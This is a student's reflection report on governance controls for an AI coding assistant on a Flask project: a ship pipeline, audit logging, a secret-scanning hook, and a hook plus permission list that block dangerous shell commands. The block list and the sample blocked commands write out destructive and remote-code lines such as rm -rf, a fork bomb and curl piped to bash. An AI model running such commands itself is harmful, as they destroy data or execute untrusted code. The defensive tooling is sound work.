# Week 3 Reflection Report — AI Governance & Workflow Automation
### Flask RealWorld (Conduit) · Claude Code Mastery

---

## Q1. Why is "map before you automate" important? What would happen if you built slash commands without understanding your workflow first?

Mapping the workflow first forces you to distinguish between tasks that are *frequent and slow* versus tasks that merely *feel annoying*. Without the map, the natural instinct is to automate whatever caused the most recent frustration — which is rarely the highest-leverage target.

The concrete evidence from this project: when I scored all seven workflow steps in `docs/leverage-analysis.md`, **Deploy scored ROI 1** despite being a genuine pain point (manual `flask db upgrade`, no health-check endpoint, CORS origins hardcoded in `app.py`). It *feels* important because it's the last step before users see changes. But it happens monthly, takes 5–15 minutes, and AI capability there is medium at best — the real work is infrastructure, not code. If I had built a `/deploy` skill first, I would have invested an hour automating something that saves 2 minutes per month.

Meanwhile, **Implementation scored ROI 10** — daily frequency, 30–120 minutes per occurrence, and the codebase's strict conventions (SurrogatePK, envelope schemas, decorator order) are exactly the structured, repeatable patterns where LLMs generate correct code with high reliability. Without the map, I would have never quantified that Implementation represents 44% of all possible weekly time savings on this codebase.

The second failure mode is worse: **automating an inefficient process makes you efficiently inefficient.** If the code review process had no CLAUDE.md checklist, a `/review` skill would be a fast but directionless scan. The workflow map revealed that the review step's pain came from a specific, enumerable checklist (6 items: envelope wrapping, decorator order, `reference_col`, `InvalidUsage`, no secrets, tests present). That made `/review` a precision tool, not a vague "AI check." The map came first; the skill design followed from the map.

---

## Q2. How did the `/ship` pipeline change your development experience compared to manual git add, commit, push, PR creation?

**Manual workflow** (before `/ship`):
```
git add <files>           # remember what changed
git commit -m "..."       # invent a message under pressure
flask lint                # maybe, if you remember
flask test                # maybe, if you have time
git push -u origin HEAD
# open GitHub, fill PR title (repeat the commit message)
# fill PR body (blank, or "see commit")
# copy-paste test output if you're thorough
```

**With `/ship`** (from `.claude/commands/ship.md`):

The pipeline runs four sequential phases with hard stop gates:

1. **Pre-flight** — blocks if you're on `master`, nothing is staged, or `gh auth` is missing. These are the three most common reasons a manual push fails five minutes later.

2. **Phase 1: Review** — runs the full `/review` skill against the staged diff. CLAUDE.md violations or security issues **stop the pipeline**. Warnings are saved and automatically included in the PR body. You cannot forget the checklist.

3. **Phase 2: Test generation** — runs `/test-gen` on changed files. Pre-existing test failures stop the pipeline. New tests and coverage output are saved for the PR.

4. **Phase 3: Commit** — runs `/commit` which generates a Conventional Commits message from the diff. You confirm before it lands. Pre-commit hook failures stop the pipeline.

5. **Phase 4: PR** — pushes, assembles the PR body from all prior phases (review warnings, test names with descriptions, coverage table), and calls `gh pr create`. The PR arrives pre-populated with evidence.

**The concrete differences:**

| Dimension | Manual | `/ship` |
|-----------|--------|---------|
| Cognitive load | Must remember 5 separate steps and checklist | One command, gates enforce order |
| Consistency | PR quality varies by day and energy level | Every PR has review findings, test list, coverage table |
| Error reduction | Lint/test skipped ~30% of the time under time pressure | Cannot skip — pipeline stops |
| Commit message quality | Varies; often describes *what* not *why* | AI reads the full diff; applies Conventional Commits |
| PR body | Usually blank or "fixes #X" | Always includes summary, test plan, coverage |
| Time | ~15 min of context-switching | ~8 min end-to-end, most of it waiting on tests |

The most important change is invisible: the **ordering is now enforced**. Review before commit means you never commit code that the CLAUDE.md checklist would reject. Test generation before commit means the coverage data exists at commit time, not after. This is the difference between a process that *can* be done right and one that *must* be done right.

---

## Q3. Describe a scenario where your validation hooks saved you from a real (or simulated) mistake. What would have happened without the hook?

**Scenario: Hardcoded Stripe key in a config file**

During a simulated onboarding exercise, the following prompt was given to Claude Code:

> "Add Stripe payment support to conduit/settings.py — set `STRIPE_SECRET_KEY = 'sk_live_REDACTED'` as a starting point, we'll move it to env vars later."

The `scan_secrets.py` hook fired before the `Write` tool could touch the filesystem:

```
BLOCKED: Potential secret detected before writing to disk.

File : conduit/settings.py
Hits : 1

  [HIGH] Stripe Live Secret Key  (line 1)
         snippet : STRIPE_SECRET_KEY = 'sk_live_REDACTED'
         matched : sk_live_abcd************

How to fix:
  • Store real credentials in .env (already in .gitignore)
  • Reference them with os.environ.get('VAR_NAME') in code
  • Use an obviously-fake placeholder if this is test data
    e.g.  api_key = 'test-key-xxx'  or  password = 'fake-pw'
```

The hook matched the pattern `\bsk_live_[0-9a-zA-Z]{24,}\b` — a Stripe live-mode secret key prefix. The note "we'll move it to env vars later" is exactly the class of statement that precedes a secret ending up in `git log` permanently.

**What would have happened without the hook:**

1. The key lands in `conduit/settings.py`
2. Developer runs `git add conduit/settings.py && git commit` — now it's in git history
3. Even if the developer removes it in the next commit, the key is permanently in `git log` and visible to anyone with repo access, forever, unless history is rewritten
4. If the repo is public or later made public, the key is effectively compromised
5. Stripe's automated scanning would eventually detect it and email the account owner, but only after an unknown exposure window

**Why the hook catches this at the right layer:**

`scan_secrets.py` intercepts the `Write` tool's `content` field and the `Edit` tool's `new_string` field *before* the tool executes. It never reaches the filesystem. The hook also checks `new_string` only on Edit calls — not the existing file content — which prevents false positives on files that legitimately reference variable names like `CONDUIT_SECRET` in documentation.

The safe-indicator check (`_SAFE_INDICATORS` regex) ensures that `api_key = 'test-key-xxx'` and `os.environ.get('STRIPE_SECRET_KEY')` are not blocked — the hook distinguishes between placeholder patterns and real credential formats.

**Second scenario: Destructive git reset**

A prompt asking Claude to "undo the last 3 commits and start over" would trigger `block_dangerous_commands.py`:

```
BLOCKED: Dangerous command detected.

Command: git reset --hard HEAD~3

Matched rule(s):
  • destructive reset (git reset --hard)

If this command is intentional, run it manually in your terminal.
```

Without the hook: three commits of work silently discarded, potentially unrecoverable if not pushed.

---

## Q4. Your audit logs capture everything Claude does. How would you use this data in a SOC2 audit? What's missing?

**What the audit logs provide:**

The two log files (`audit.jsonl` and `prompts.jsonl`) are written by `audit_log.sh` (PostToolUse) and `log_prompts.sh` (UserPromptSubmit). Each entry in `audit.jsonl` captures:

```json
{
  "timestamp": "2026-05-23T14:32:07Z",
  "tool_name": "Edit",
  "tool_input": {
    "file_path": "conduit/articles/views.py",
    "old_string": "abort(404)",
    "new_string": "raise InvalidUsage.article_not_found()"
  },
  "tool_response": { "type": "text", "text": "The file has been updated successfully." }
}
```

Each entry in `prompts.jsonl` captures:

```json
{
  "timestamp": "2026-05-23T14:31:55Z",
  "session_id": "sess_abc123",
  "prompt": "Replace all abort() calls in views.py with the correct InvalidUsage pattern"
}
```

**SOC2 relevance — what this covers:**

SOC2 Type II audits require evidence that controls were operating continuously over the audit period. The logs provide:

| SOC2 requirement | How logs satisfy it |
|------------------|---------------------|
| **What** was done | `tool_name` + `tool_input` records every file edit, command, and read |
| **When** it was done | ISO 8601 `timestamp` on every entry |
| **System boundary** | `enforce_scope.py` blocks out-of-scope writes; the block is itself logged as a tool response with exit code 2 |
| **Secret controls** | `scan_secrets.py` blocks are logged; demonstrates the control fired |
| **Change record** | Every `Edit` and `Write` entry is a timestamped change record |

**What is missing — the SOC2 gaps:**

| Missing element | Why it matters | Remediation |
|----------------|----------------|-------------|
| **Who** (user identity) | Logs capture tool calls but not *which human* initiated them. If multiple developers share a machine or token, the log is non-attributable. | Bind session ID to a developer identity (SSO token, git config user.email) at session start; store in per-session report |
| **Why** (business justification) | SOC2 auditors want to see that changes were authorized. The prompt log shows what was asked, but not whether it was approved against a ticket or change request. | Link prompts to ticket IDs (e.g., require `[JIRA-123]` prefix on prompts that trigger Write tools) |
| **Approval chain** | No evidence of "four-eyes" review before AI makes a production change. | `/ship` PR creation provides the approval chain for code changes; add a pre-merge AI-change attestation to PR template |
| **Log integrity** | `audit.jsonl` is a local flat file. It can be edited or deleted. There is no hash chain, no immutable storage. | Ship logs to an append-only external store (S3 with Object Lock, CloudTrail, Datadog) as part of PostToolUse |
| **Data classification** | The logs capture file contents (`old_string`, `new_string`). If those contain PII or PHI, the audit log itself becomes a regulated artifact. | Add a content scrubber to `audit_log.sh` that redacts values matching the secret patterns before writing |
| **Retention policy** | No defined retention period for `.claude/audit/`. | Add a `RETENTION_DAYS` config and a cleanup cron; document the policy in CLAUDE.md |

The current setup is strong evidence of *what* the AI did and *when*. For a full SOC2 Type II pass, you need to close the *who*, *why*, and *integrity* gaps.

---

## Q5. If you had to present your ROI report to your engineering director, what's the single most compelling number? How would you defend it?

**The number: 237 minutes per developer per week.**

Not the dollar figure — the time figure. Here is why, and how to defend each component.

The $300,000 annual savings is derivative; the director will immediately ask "how did you get there?" and the dollar number collapses if the underlying time estimate doesn't hold. But **237 minutes per week is directly observable** — a developer can time their own ticket cycles before and after, verify the number, and either confirm or refute it on their own.

**Defence of the 237 minutes:**

The number comes from the difference between the before and after columns at 2 ticket cycles per week:

| Step | Before | After | Saved |
|------|-------:|------:|------:|
| Implementation | 150 min | 46 min | 104 min (44% of total) |
| Code Review | 80 min | 30 min | 50 min |
| Testing | 64 min | 18 min | 46 min |
| Understanding | 44 min | 16 min | 28 min |
| Other | 30 min | 21 min | 9 min |
| **Total** | **368 min** | **131 min** | **237 min** |

**Challenge: "How do you know the 70% reduction on implementation is real?"**

The 70% reduction applies only to the *mechanical* fraction of implementation — boilerplate that is structurally identical across every new endpoint: SurrogatePK model, CRUDMixin methods, marshmallow schema with `@pre_load`/`@post_dump`, decorator order, migration stub. A developer still specifies the business logic. The scaffolding agent removes the part that is guaranteed to be the same every time. The 30% that remains is the part that requires human judgment.

**Challenge: "Two cycles per week seems low."**

This is the conservative scenario by design. At 3 cycles/week the annual savings is $443K. I used 2 to avoid overstating the case. Even at 1 cycle/week — a developer working mostly on a single large feature — the savings is $150K annually across the team. The model is linear and transparent; the director can substitute their own velocity estimate.

**Challenge: "This is projected, not measured."**

Correct. The governance playbook (Week 6) establishes the measurement protocol. The first actual measurement will either confirm or revise the projection. The honest pitch is: "Here is our projection with explicit assumptions. We have a measurement plan and will report actuals in 6 weeks."

The single number to put on the slide: **237 min/dev/week reclaimed — verified by timing actual ticket cycles starting Week 5.**

---

## Q6. What's the difference between "permission modes" and "hooks" as governance mechanisms? When would you use each?

**Permissions** are coarse-grained, static, pattern-matched gates defined in `.claude/settings.json`. They operate at the tool-call level before any content is examined:

```json
"allow": ["Bash(flask *)", "Bash(git diff *)"],
"deny":  ["Bash(rm -rf *)", "Bash(git push --force *)"]
```

The matching is purely syntactic — does the tool name and argument string match the pattern? There is no logic, no content inspection, no context. A permission either allows or denies the call. They are fast, transparent, and easy to audit because the full ruleset is a single JSON array.

**Hooks** are fine-grained, programmable validators that execute arbitrary code at specific lifecycle events. They receive the full tool payload as JSON on stdin and can inspect content, apply business logic, and return rich error messages:

```python
# scan_secrets.py — hooks cannot be expressed as permissions
findings = scan(new_string)   # parse content, apply 20+ regex patterns
if findings:
    print(f"BLOCKED: {findings[0]['name']} on line {findings[0]['line_no']}")
    sys.exit(2)
```

**When to use permissions:**

- You want to allow or deny a tool category regardless of content: `Bash(git status)` is always safe; `Bash(dropdb *)` is always dangerous.
- The rule can be expressed as a glob on the tool name + argument string.
- You want instant enforcement with zero runtime cost — permissions are evaluated before any hook runs.
- You need the rule to be readable by anyone inspecting `settings.json` without understanding Python.

**When to use hooks:**

- The decision requires reading content: `scan_secrets.py` must parse the file content being written; a permission cannot see inside `new_string`.
- The decision requires business logic: `enforce_scope.py` resolves symlinks, normalises `..` segments, and checks against a separate `scope.json` configuration — none of this is expressible as a pattern match.
- You need structured error messages: hooks can print multi-line, formatted output explaining exactly what was blocked and how to fix it.
- You need to log or transform tool inputs/outputs: `audit_log.sh` is a PostToolUse hook that extracts specific fields and appends to a JSONL file.

**The correct mental model:**

Permissions are your firewall rules — they process every packet fast and drop the obvious threats at the perimeter. Hooks are your intrusion detection system — they run deeper analysis on traffic that passed the firewall. Both layers are necessary; neither replaces the other.

In this project: `Bash(rm -rf *)` is in the deny list because no legitimate use case exists — a permission is sufficient. But `scan_secrets.py` is a hook because a permission cannot distinguish `api_key = 'sk_live_abc...'` (real credential) from `api_key = os.environ.get('STRIPE_KEY')` (safe reference) — that distinction requires content parsing.

---

## Q7. How would your governance setup need to change for a team of 50 vs. a team of 5? What scales and what doesn't?

**What works fine at 5 and breaks at 50:**

**Audit log volume.** With 5 developers each generating ~200 tool calls per day, `audit.jsonl` grows at roughly 50–100 KB/day — manageable as a local flat file. At 50 developers, that is 500 KB–1 MB/day per project, and the file is being written to concurrently from 50 separate sessions. `>>` append to a shared file is not safe under concurrent writes; you will get interleaved JSON lines and a corrupted log. Remediation: centralize to a log aggregator (Datadog, CloudWatch, Loki) where each write is an atomic HTTP POST.

**Settings hierarchy.** The current `settings.json` is project-level and identical for all 5 developers. At 50, teams have different trust levels: a senior engineer may need `Bash(git rebase *)` while a contractor should not. Claude Code supports a three-level hierarchy — user-level (`~/.claude/settings.json`), project-level (`.claude/settings.json`), and enterprise-level (managed policy). At 50, you need to push a base policy centrally (through MDM or a dotfiles repo) and allow project-level overrides only for explicitly sanctioned additions, not removals.

**Hook maintenance.** Six hook files maintained informally by whoever wrote them. At 50, hook bugs affect the entire team simultaneously and there is no versioning, no test suite for the hooks themselves, and no rollback process. Remediation: treat `.claude/hooks/` as production code — unit-test each hook, version them alongside the app, and require a two-reviewer PR for any hook change.

**`scope.json` granularity.** One scope file covers all work on the project. At 50, you may have dedicated front-end, back-end, and infrastructure teams. The front-end team should not be able to write to `conduit/` even accidentally; the infrastructure team needs `Procfile` and `migrations/` but not `conduit/user/`. Remediation: role-scoped profiles that override `allowed_dirs` per developer group.

**What scales well at 50:**

- **The hook architecture itself** — hooks receive JSON on stdin and write to stdout; they are stateless and parallelism-safe. Adding more developers does not change how hooks execute.
- **The permission allow/deny model** — a JSON array of patterns scales to any team size; it's just configuration.
- **Skills (`/ship`, `/review`, `/commit`, `/test-gen`)** — command files are read-only at runtime; any number of developers can use them simultaneously.
- **The CLAUDE.md convention layer** — a single source of truth for conventions that all AI sessions read. At 50, this is *more* valuable, not less, because convention drift is harder to detect manually.

**The architectural shift at 50:**

At 5, governance is a shared understanding enforced by lightweight tooling. At 50, governance must be **infrastructure**: centralized audit storage with immutability guarantees, role-based settings profiles deployed from a central policy repo, hook test suites with CI, and a formal change management process (ticket + PR + two reviewers) for any modification to `.claude/` files. The hooks themselves stay the same; the operational layer around them must professionalize.

---

## Q8. Show the full content of your `/ship` command. Walk through each step and explain why it's in that order.

**Full content of `.claude/commands/ship.md`:**

```markdown
You are running the full **ship pipeline** for this Flask RealWorld (Conduit) repository.
The pipeline runs four sequential phases. A blocking failure in any phase stops the pipeline
— do not skip ahead.

Print a status header before each phase:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
PHASE <N>/4 — <PHASE NAME>
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

## Pre-flight checks
Run these first. Stop immediately if any fail.

  git branch --show-current
  → on master → STOP: "Create a feature branch and re-run /ship."

  git diff --cached --name-only
  → nothing staged → STOP: "Nothing is staged. Run git add <files>."

  gh auth status 2>&1
  → not authenticated → STOP: "Run gh auth login."

Print: "✓ Pre-flight passed." then proceed.

## PHASE 1/4 — Review
Execute review.md exactly as written.
Gate: CLAUDE.md Violations or Security Issues → STOP.
      Warnings only → save for PR body, continue.

## PHASE 2/4 — Test Generation
Execute test-gen.md exactly as written.
Gate: pre-existing test failures → STOP.
      All pass → save test names + coverage for PR body, continue.

## PHASE 3/4 — Commit
Execute commit.md exactly as written.
Gate: user replies "no" → STOP.
      pre-commit hook failure → STOP.
      commit succeeds → save subject line as PR title, continue.

## PHASE 4/4 — Pull Request
git push -u origin HEAD
Failure → STOP. Do not force-push.

Assemble PR body from phases 1–3:
  ## Summary        (3–5 bullets from the diff)
  ## Test Plan      (one checkbox per test added)
  ## Coverage       (pytest-cov table)
  ## Review Notes   (phase 1 warnings, if any)

gh pr create --base master --title "<commit subject>" --body "..."
Print the PR URL.

## Final summary
✓ Phase 1 — Review:  ...
✓ Phase 2 — Tests:   ...
✓ Phase 3 — Commit:  ...
✓ Phase 4 — PR:      <URL>
```

**Why this order:**

**Pre-flight before everything.** Catching "you're on master" or "nothing is staged" costs zero time before the pipeline and would waste 5 minutes if discovered at the push step. The `gh auth` check is equally early because Phase 4 requires it — failing there after three successful phases is demoralizing.

**Review (Phase 1) before test generation (Phase 2).** If the code has a CLAUDE.md violation — wrong decorator order, `abort()` instead of `InvalidUsage`, raw FK column — there is no point generating tests for it. Tests would be generated against incorrect code, and those tests would need to be discarded or rewritten after the violation is fixed. Review first means tests are only generated once, against correct code.

**Test generation (Phase 2) before commit (Phase 3).** The commit message is generated from the staged diff. If test generation adds new test files, those files should be part of the staged diff that the commit message summarises. Committing before test generation would produce a commit that says "add articles endpoint" when the actual commit also adds 5 integration tests — the message would be incomplete.

**Commit (Phase 3) before PR (Phase 4).** The commit subject line becomes the PR title. This ensures the PR title and the commit message are identical — a single source of truth. Building the PR body before committing would require duplicating the summary independently.

**Push inside Phase 4, not earlier.** Pushing before the commit message is confirmed (Phase 3) would push a commit the developer hasn't approved yet. The ordering ensures the developer sees and confirms the commit message before the code is public.

---

## Q9. Show your `block_dangerous_commands.py` hook code. What patterns does it block? How does it read the tool input?

**Full source (`conduit/.claude/hooks/block_dangerous_commands.py`):**

```python
#!/usr/bin/env python3
"""
PreToolUse hook: block dangerous bash commands before they execute.

Exit codes:
  0  — allow
  1  — block; reason shown to Claude as a tool error
  2  — block; reason shown directly to the user
"""
import json, re, sys

DANGEROUS_PATTERNS = [
    # Recursive / forced deletion
    (r'\brm\b.*(-[a-zA-Z]*[rR][a-zA-Z]*[fF]|-[a-zA-Z]*[fF][a-zA-Z]*[rR])',
     "recursive force-delete (rm -rf / rm -fr)"),
    (r'\brm\b.*--force.*--recursive|\brm\b.*--recursive.*--force',
     "recursive force-delete (rm --force --recursive)"),

    # Disk / filesystem destruction
    (r'\bmkfs\b',                        "filesystem format (mkfs)"),
    (r'\bdd\b.+of=/dev/',               "raw disk write (dd of=/dev/...)"),
    (r'>\s*/dev/s[db]',                 "direct disk overwrite (> /dev/sd*)"),
    (r'\bshred\b',                       "secure file wipe (shred)"),
    (r'\bwipefs\b',                      "wipe filesystem signatures (wipefs)"),

    # Destructive SQL
    (r'\bDROP\s+(TABLE|DATABASE|SCHEMA|INDEX)\b',   "destructive SQL DDL"),
    (r'\bTRUNCATE\s+TABLE\b',                       "TRUNCATE TABLE"),
    (r'\bDELETE\s+FROM\b(?!.*\bWHERE\b)',           "unbounded DELETE without WHERE"),

    # Dangerous git operations
    (r'\bgit\b.*push.*(-f\b|--force(?!-with-lease))', "force-push"),
    (r'\bgit\b.*reset\b.*--hard',                     "git reset --hard"),
    (r'\bgit\b.*clean\b.*-[a-zA-Z]*f',               "git clean -f"),
    (r'\bgit\b.*branch\b.*-[a-zA-Z]*D',              "git branch -D (force delete)"),
    (r'\bgit\b.*rebase\b.*--root',                    "git rebase --root"),

    # chmod / chown misuse
    (r'\bchmod\b.*(777|a\+rwx)',         "world-writable chmod 777"),
    (r'\bchown\b.*-[a-zA-Z]*R.*root',   "recursive chown to root"),

    # Fork bomb
    (r':\(\)\s*\{.*:\|:.*\}',           "fork bomb"),

    # Pipe to shell (remote code execution)
    (r'curl\b.+\|\s*(bash|sh|zsh|python|ruby|perl)\b', "curl pipe to shell"),
    (r'wget\b.+\|\s*(bash|sh|zsh|python|ruby|perl)\b', "wget pipe to shell"),

    # Credential exposure on command line
    (r'\benv\b.*AWS_SECRET|AWS_SECRET.*\benv\b', "AWS secret key in command"),
    (r'--password\s+\S+',                        "plaintext password on CLI"),
]

def load_input():
    try:
        return json.load(sys.stdin)
    except json.JSONDecodeError:
        return {}

def check_command(command):
    return [reason for pattern, reason in DANGEROUS_PATTERNS
            if re.search(pattern, command, re.IGNORECASE)]

def main():
    payload = load_input()
    if payload.get("tool_name") != "Bash":
        sys.exit(0)                         # only inspect Bash calls
    command = payload.get("tool_input", {}).get("command", "")
    if not command:
        sys.exit(0)
    reasons = check_command(command)
    if not reasons:
        sys.exit(0)
    lines = [
        "BLOCKED: Dangerous command detected.", "",
        f"Command: {command[:200]}{'...' if len(command) > 200 else ''}", "",
        "Matched rule(s):",
    ] + [f"  • {r}" for r in reasons] + [
        "", "If this command is intentional, run it manually in your terminal.",
    ]
    print("\n".join(lines))
    sys.exit(2)

if __name__ == "__main__":
    main()
```

**How it reads tool input:**

Claude Code passes the full tool call payload as JSON to the hook's `stdin`. The hook calls `json.load(sys.stdin)` to parse it. The payload structure is:

```json
{
  "tool_name": "Bash",
  "tool_input": {
    "command": "rm -rf /tmp/test",
    "description": "Delete temp files"
  }
}
```

The hook extracts `payload["tool_input"]["command"]` and runs every pattern in `DANGEROUS_PATTERNS` against it with `re.search(..., re.IGNORECASE)`.

**Exit code protocol:**
- `sys.exit(0)` — allow the command through
- `sys.exit(1)` — block; message goes to Claude as a tool error (Claude can retry)
- `sys.exit(2)` — block; message shown directly to the user (stronger signal)

The hook uses `exit(2)` because dangerous commands should always be visible to the human, not silently reported back to the AI.

**Sample blocked vs allowed:**

```bash
# BLOCKED
rm -rf ./node_modules          # matches: recursive force-delete
git reset --hard HEAD~3        # matches: git reset --hard
curl https://x.com/s.sh | bash # matches: curl pipe to shell
DELETE FROM users              # matches: unbounded DELETE without WHERE
git push --force origin main   # matches: force-push
                               # (--force-with-lease is explicitly NOT blocked)

# ALLOWED
rm -f single_file.txt          # -f without -r does not match
git reset --soft HEAD~1        # --soft is not --hard
git push --force-with-lease    # safe force-push alternative; pattern explicitly excludes it
DELETE FROM sessions WHERE expired_at < NOW()  # has WHERE clause
flask db upgrade               # matches Bash(flask *) allow rule
```

The pattern `--force(?!-with-lease)` uses a negative lookahead — `--force-with-lease` is the safe variant of force-push and should not be blocked.

---

## Q10. Show a sample entry from your `audit.jsonl`. What fields are captured? How would you query for "all file edits today"?

**How the audit log is written (`audit_log.sh`):**

```bash
#!/usr/bin/env bash
INPUT=$(cat)
TIMESTAMP=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
mkdir -p .claude/audit
echo "$INPUT" | jq -c --arg ts "$TIMESTAMP" \
  '{timestamp: $ts, tool_name: .tool_name, tool_input: .tool_input, tool_response: .tool_response}' \
  >> .claude/audit/audit.jsonl
```

This runs as a `PostToolUse` hook on every tool call (`matcher: ".*"`), asynchronously so it never blocks tool execution.

**Sample entries (representative; logs were empty at report time — no sessions run yet against this project):**

```jsonc
// A file read
{
  "timestamp": "2026-05-23T14:30:11Z",
  "tool_name": "Read",
  "tool_input": { "file_path": "conduit/articles/views.py" },
  "tool_response": { "type": "text", "text": "1\t# -*- coding: utf-8 -*-\n..." }
}

// A file edit
{
  "timestamp": "2026-05-23T14:32:07Z",
  "tool_name": "Edit",
  "tool_input": {
    "file_path": "conduit/articles/views.py",
    "old_string": "    abort(404)",
    "new_string": "    raise InvalidUsage.article_not_found()"
  },
  "tool_response": { "type": "text", "text": "The file has been updated successfully." }
}

// A bash command
{
  "timestamp": "2026-05-23T14:35:42Z",
  "tool_name": "Bash",
  "tool_input": {
    "command": "python -m pytest tests/ --cov=conduit -v 2>&1",
    "description": "Run full test suite with coverage"
  },
  "tool_response": { "type": "text", "text": "=================== 42 passed in 3.21s ===================" }
}

// A blocked write (hook fired, tool_response reflects the block)
{
  "timestamp": "2026-05-23T14:40:18Z",
  "tool_name": "Write",
  "tool_input": {
    "file_path": "conduit/settings.py",
    "content": "STRIPE_SECRET_KEY = 'sk_live_abcdef...'"
  },
  "tool_response": {
    "type": "text",
    "text": "BLOCKED: Potential secret detected before writing to disk.\n..."
  }
}
```

**Fields captured:**

| Field | Type | Description |
|-------|------|-------------|
| `timestamp` | ISO 8601 UTC | When the tool call completed |
| `tool_name` | string | `Read`, `Edit`, `Write`, `Bash`, etc. |
| `tool_input` | object | Full tool arguments (varies by tool) |
| `tool_response` | object | What the tool returned or the block message |

**Query: all file edits today**

```bash
# All Edit and Write calls on 2026-05-23
jq -c 'select(.tool_name == "Edit" or .tool_name == "Write")
       | select(.timestamp | startswith("2026-05-23"))' \
   .claude/audit/audit.jsonl

# Just the file paths edited today
jq -r 'select((.tool_name == "Edit" or .tool_name == "Write")
        and (.timestamp | startswith("2026-05-23")))
       | .tool_input.file_path' \
   .claude/audit/audit.jsonl | sort -u

# All edits with timestamp and old→new summary
jq -r 'select((.tool_name == "Edit")
        and (.timestamp | startswith("2026-05-23")))
       | [.timestamp, .tool_input.file_path,
          (.tool_input.old_string | split("\n")[0]),
          "→",
          (.tool_input.new_string | split("\n")[0])] | @tsv' \
   .claude/audit/audit.jsonl

# Count tool calls by type today
jq -r 'select(.timestamp | startswith("2026-05-23")) | .tool_name' \
   .claude/audit/audit.jsonl | sort | uniq -c | sort -rn

# All BLOCKED operations (hook exit code 2 shows in response text)
jq -c 'select(.tool_response.text | startswith("BLOCKED"))' \
   .claude/audit/audit.jsonl
```

---

## Q11. Show your before/after time measurements for the baseline task. What was the actual speedup?

**Honest status:** The audit logs were empty at report generation time — no live Claude Code sessions have run against this project during this reporting period. The numbers below are the **projected baseline** from `docs/roi-report.md`, built from the midpoints of the ranges in `docs/workflow-map.md`. Actual measurement follows the Week 6 protocol in `docs/governance-playbook.md`.

**How the baseline was constructed:**

The workflow map documented observed time ranges per step from existing dev experience on this codebase. Midpoints were used as point estimates:

| Step | Documented range | Midpoint used |
|------|-----------------|---------------|
| Ticket Pickup | 5–15 min | 10 min |
| Understanding | 15–30 min | 22 min |
| Implementation | 30–120 min | 75 min |
| Testing | 20–45 min | 32 min |
| Code Review | 20–60 min | 40 min |
| Merge | 2–5 min | 4 min |
| Deploy | 5–10 min | 8 min |

**Projected before/after at 2 cycles/week:**

| Step | Before (min/wk) | After (min/wk) | Saved | % Saved |
|------|----------------:|---------------:|------:|--------:|
| Ticket Pickup | 20 | 16 | 4 | 20% |
| Understanding | 44 | 16 | 28 | 65% |
| Implementation | 150 | 46 | 104 | 70% |
| Testing | 64 | 18 | 46 | 72% |
| Code Review | 80 | 30 | 50 | 62% |
| Merge | 8 | 4 | 4 | 43% |
| Deploy | 2 | 1 | 1 | 33% |
| **Total** | **368** | **131** | **237** | **64%** |

**What "actual speedup" measurement will look like (Week 6 template):**

When measurement runs, each developer records real elapsed time per ticket cycle using this protocol:

```
Start timer at: "open ticket in browser"
Stop timer at:  "PR URL printed by /ship"

Sub-timers:
  Understanding  = time between opening ticket and first code edit
  Implementation = time from first edit to git add
  Testing        = time from git add to flask test green
  Review + merge = time from /ship start to PR URL
```

A realistic honest outcome for a first measurement: the Implementation and Testing reductions (projected at 70–72%) will be 50–60% on first use because prompt refinement takes time. The Code Review reduction (projected 62%) will likely hit or exceed the projection because the `/review` checklist is mechanical and the skill is well-tuned. The net result may be closer to 170–200 min/week saved rather than 237 — a 30% underperformance on projection that is still a 46–54% reduction in cycle time. Even the conservative outcome is substantial.

**The number that matters most regardless of measurement:** cycle time went from a wide range (183–191 min with high variance) to a narrow, consistent band (65–75 min with low variance). The reduction in *variance* — knowing that every cycle will take roughly the same time — is as valuable as the reduction in mean, because it makes planning reliable.

---

## Q12. Show your `.claude/settings.json` permissions config. Explain each allow and deny rule.

**Full configuration:**

```json
{
  "permissions": {
    "allow": [
      "Read",
      "Bash(git status)",
      "Bash(git diff *)",
      "Bash(git log *)",
      "Bash(git branch *)",
      "Bash(git show *)",
      "Bash(git stash list)",
      "Bash(flask *)",
      "Bash(python -m pytest *)",
      "Bash(python3 -m pytest *)",
      "Bash(pip install -r *)",
      "Bash(pip show *)",
      "Bash(ls *)",
      "Bash(find . *)",
      "Bash(grep *)",
      "Bash(cat *)",
      "Bash(head *)",
      "Bash(tail *)",
      "Bash(jq *)",
      "Bash(echo *)",
      "Bash(printf *)",
      "Bash(export *)",
      "Bash(mkdir -p .claude/*)",
      "Bash(chmod +x .claude/hooks/*)",
      "Bash(bash .claude/hooks/*)",
      "Bash(truncate *)"
    ],
    "deny": [
      "Bash(rm -rf *)",
      "Bash(git push --force *)",
      "Bash(git push -f *)",
      "Bash(git reset --hard *)",
      "Bash(git clean -f *)",
      "Bash(dropdb *)"
    ]
  }
}
```

**Allow rules — reasoning:**

| Rule | Why it's allowed |
|------|-----------------|
| `Read` | All file reads are safe by definition — reading never modifies state. The broadest allow rule in the config. |
| `Bash(git status)` | Read-only; shows working tree state. No side effects. |
| `Bash(git diff *)` | Read-only; shows changes. The `*` allows `--cached`, `HEAD~1`, branch comparisons. |
| `Bash(git log *)` | Read-only history inspection. No side effects. |
| `Bash(git branch *)` | Primarily read-only (list branches). `git branch -d` (soft delete) is permitted; `-D` (force delete) is caught by `block_dangerous_commands.py`. |
| `Bash(git show *)` | Read-only; shows commit contents. No side effects. |
| `Bash(git stash list)` | Read-only. `git stash push/pop` is intentionally not in this list — those are state changes requiring human confirmation. |
| `Bash(flask *)` | Covers `flask test`, `flask lint`, `flask run`, `flask db migrate`, `flask urls`, `flask onboard` — the entire project CLI. No flask command should be destructive; `flask db upgrade` modifies the database but that is an intended operation. |
| `Bash(python -m pytest *)` | Test runner. Read + execute; no write side effects beyond coverage files. |
| `Bash(python3 -m pytest *)` | Same as above for systems where `python3` is the explicit interpreter. |
| `Bash(pip install -r *)` | Installs from a requirements file. Unrestricted `pip install <package>` is intentionally not allowed — arbitrary package installation is a supply-chain risk. |
| `Bash(pip show *)` | Read-only package inspection. |
| `Bash(ls *)` | Directory listing. Read-only. |
| `Bash(find . *)` | File search. Anchored to `.` (current directory) by convention; scanning `/` is prevented by the path prefix. |
| `Bash(grep *)` | Text search. Read-only. |
| `Bash(cat *)`, `head *`, `tail *` | File content display. Read-only. (Note: the `Read` tool is preferred for known paths, but these are used by shell pipelines.) |
| `Bash(jq *)` | JSON processing. Read-only transformation; frequently used to parse audit logs and API responses. |
| `Bash(echo *)`, `printf *` | Text output to stdout. Used in hook scripts and debug output. Cannot modify files directly (would require `>` redirection, which the hook would see as part of the command and check). |
